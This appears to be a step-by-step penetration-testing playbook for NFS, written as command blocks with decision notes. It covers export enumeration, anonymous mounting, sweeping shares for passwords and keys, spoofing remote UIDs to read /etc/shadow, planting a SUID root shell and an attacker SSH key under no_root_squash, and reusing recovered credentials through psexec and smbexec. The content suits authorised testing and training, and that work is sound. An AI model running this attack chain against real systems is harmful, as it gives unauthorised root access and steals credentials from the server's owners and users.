> **Purpose:** NFS is the quiet path to root. Find the export, mount it, read the backups, then turn `no_root_squash` or a numeric UID mismatch into a shell. Every step below starts from an open 111/2049 and assumes you have not authenticated anywhere yet.

## Detect NFS

### Step 01 — Confirm the RPC surface

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -Pn -sV -sC -p111,2049 <TARGET_IP>
rpcinfo -p <TARGET_IP>
```

**Look for:** `nfs` and `mountd` in the rpcinfo table, plus the NFS version banner.
**Decision:** `mountd` has a dynamic port → Step 02 queries it through rpcbind. Port 111 filtered but 2049 open → try NFSv4 directly in Step 03.
**Next:** Step 02.
**Common mistake:** scanning only TCP 2049. rpcbind and mountd are TCP and UDP; a firewall often allows one and not the other.
**Evidence:** the nmap service table and the full `rpcinfo -p` output.

### Step 02 — List the exports

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
showmount -e <TARGET_IP>
nmap -p111 --script nfs-showmount,nfs-statfs <TARGET_IP>
showmount -a <TARGET_IP>
```

**Look for:** an export list containing `*`, your subnet, or a single host, and the free space reported by `nfs-statfs`.
**Decision:** any export you can reach → Step 03. `showmount` empty but 2049 open → mount `<TARGET_IP>:/` and walk the NFSv4 pseudo-root.
**Next:** Step 03.
**Common mistake:** treating `showmount -a` as proof of who is connected. It is built from the server's stale `rmtab`.
**Evidence:** the export list with its client allow-list.

## Anonymous access

### Step 03 — Mount an export

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo apt install nfs-common
sudo mkdir -p /mnt/nfs
sudo mount -t nfs <TARGET_IP>:/<SHARE_NAME> /mnt/nfs -o nolock
sudo mount -t nfs -o vers=3,nolock <TARGET_IP>:/<SHARE_NAME> /mnt/nfs
sudo mount -t nfs -o vers=3,nolock,proto=tcp,port=2049,mountport=20048 <TARGET_IP>:/<SHARE_NAME> /mnt/nfs
findmnt /mnt/nfs
```

**Look for:** a mounted filesystem and `findmnt` showing the source and options.
**Decision:** mount succeeds → Step 04. `Connection refused` or a hang → force v3 with `nolock`, then try the explicit `port=`/`mountport=` form.
**Next:** Step 04.
**Common mistake:** omitting `nolock` on lab servers whose lock daemon is filtered; the mount then hangs instead of failing.
**Evidence:** the mount command and the `findmnt` line showing the effective options.

### Step 04 — Sweep the mount for credentials

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
ls -laR /mnt/nfs | head -200
find /mnt/nfs -type f \( -name "*.sh" -o -name "*.conf" -o -name "*.env" -o -name "*.bak" -o -name "*.sql" \) -ls
grep -RIniE "pass(word)?|secret|api[_-]?key|token" /mnt/nfs
grep -rEIn "user(name)?[:=]|pass(word)?[:=]|DB_" /mnt/nfs
rsync -rt --no-perms /mnt/nfs/ /tmp/nfs_loot/
```

**Look for:** application configs, database dumps, private keys, and backup archives.
**Decision:** a credential appears → Step 09. No credential but `/etc` or `/` is exported → Step 05.
**Next:** Step 05 or Step 09.
**Common mistake:** using `rsync -a` as a non-root user; the ownership preservation floods the output with permission errors.
**Evidence:** the path of every interesting file and the matching line, with the secret redacted.

## Enumerate

### Step 05 — Read the server's own files

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
cat /mnt/nfs/etc/exports
cat /mnt/nfs/etc/passwd
stat -c '%u %g %n' /mnt/nfs/etc/shadow
```

**Look for:** `no_root_squash`, `insecure`, broad client ranges, and local accounts with a usable UID.
**Decision:** `no_root_squash` present → Step 07. Only `root_squash` → Step 06 still works for any file owned by a non-root UID.
**Next:** Step 06 or Step 07.
**Common mistake:** assuming `/etc/exports` is readable. It is only visible when `/` or `/etc` is exported.
**Evidence:** the export options quoted exactly, and the UID/GID of any file you can read.

### Step 06 — Assume a remote UID

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
id
ls -ln /mnt/nfs
stat -c '%u %g %n' /mnt/nfs/etc/shadow
sudo -u '#1001' cat /mnt/nfs/etc/shadow
sudo -u '#1001' cp /mnt/nfs/backup.tar /tmp/backup.tar
sudo useradd -u 1001 -M -s /bin/bash nfsuser
sudo -u nfsuser cat /mnt/nfs/etc/shadow
```

**Look for:** numeric owners that do not exist in your local passwd file, and a file that opens once you send that UID.
**Decision:** `sudo -u '#UID'` works → read or copy the protected file. Sudo refuses → create the local account with the same UID.
**Next:** Step 09 with anything you recover.
**Common mistake:** trying `sudo cat` first. With default `root_squash`, root is mapped to `nobody` and the read fails.
**Evidence:** the file owner, the UID you assumed, and the recovered content.

## Exploit

### Step 07 — Test for no_root_squash

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo touch /mnt/nfs/.wtest
stat -c '%u %g' /mnt/nfs/.wtest
```

**Look for:** `0 0` on the test file. `65534 65534` means root was squashed.
**Decision:** `0 0` → Step 08. Squashed → return to Step 06 and attack a non-root UID instead.
**Next:** Step 08.
**Common mistake:** assuming write access means SUID works. The target must also mount the export without `nosuid`.
**Evidence:** the `stat` output that proves the root mapping.

### Step 08 — Plant a root-owned payload

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo cp /bin/bash /mnt/nfs/rootbash
sudo chmod +s /mnt/nfs/rootbash
ls -l /mnt/nfs/rootbash
sudo mkdir -p /mnt/nfs/root/.ssh
sudo tee /mnt/nfs/root/.ssh/authorized_keys < ~/.ssh/id_rsa.pub
```

**Look for:** `-rwsr-xr-x root root` on the planted binary, or a writable `/root/.ssh`.
**Decision:** SUID bit survives → run it on the target with `/mnt/nfs/rootbash -p`. `nosuid` strips the bit → use the SSH key path instead.
**Next:** confirm `id` on the target, then capture proof.
**Common mistake:** planting the payload before confirming `no_root_squash`; under `root_squash` the file is owned by `nobody` and never executes as root.
**Evidence:** the file listing and the `id` output from the target.

### Step 09 — Reuse credentials you found

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
nxc smb <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' --local-auth
impacket-psexec <USERNAME>:'<PASSWORD>'@<TARGET_IP>
impacket-smbexec <USERNAME>:'<PASSWORD>'@<TARGET_IP>
ssh <USERNAME>@<TARGET_IP>
```

**Look for:** `Pwn3d!` from NetExec, or a successful SSH login as a local account.
**Decision:** local admin over SMB → psexec or smbexec. SSH works → enumerate as that user and escalate locally.
**Next:** the Linux PrivEsc page.
**Common mistake:** testing the credential only against SSH. Backups frequently contain Windows or database accounts that work elsewhere.
**Evidence:** the service, account, and result for each reuse attempt.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 2049 open | `showmount -e` (Step 02) | Assume credentials are required |
| Export allowed to `*` | Mount it (Step 03) | Skip NFS because SMB was enumerated |
| `/etc/exports` readable | Read the options (Step 05) | Guess whether root is squashed |
| `no_root_squash` | Plant a SUID shell (Steps 07-08) | Forget the target may mount `nosuid` |
| `root_squash` only | Assume a numeric UID (Step 06) | Run `sudo cat` and give up |
| Credentials in a backup | Validate them (Step 09) | Keep cracking a hash you do not need |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `showmount: RPC: Port mapper failure` | 111 or 2049 filtered | Retry from the pivot, or use NFSv4 on 2049 |
| `mount` hangs | Version or lock-daemon mismatch | `-o vers=3,nolock` |
| `mount: permission denied` | Client not in the export allow-list | Try from the allowed host or the pivot |
| Files unreadable as root | `root_squash` | Use `sudo -u '#UID'` (Step 06) |
| SUID bit disappears | Export mounted `nosuid` | Use the SSH-key path in Step 08 |

## Evidence

- The export list and the exact mount command that succeeded.
- The export options, especially `no_root_squash`, `insecure`, and the client range.
- The UID/GID that let you read a protected file.
- The `id` output that proves root on the target.

## References

- `man 5 exports`, `man 5 nfs`, `man showmount`.
- HackTricks, NFS pentesting: <https://book.hacktricks.wiki/en/network-services-pentesting/nfs-service-pentesting.html>

## Verification note

Commands were adapted from the private lotus-vault field notes and re-checked against the local `showmount` and `rpcinfo` help output. No target was contacted, so every step is **Documented**. The SUID and UID-bypass steps are environment dependent by nature: they only apply when the export options allow them.
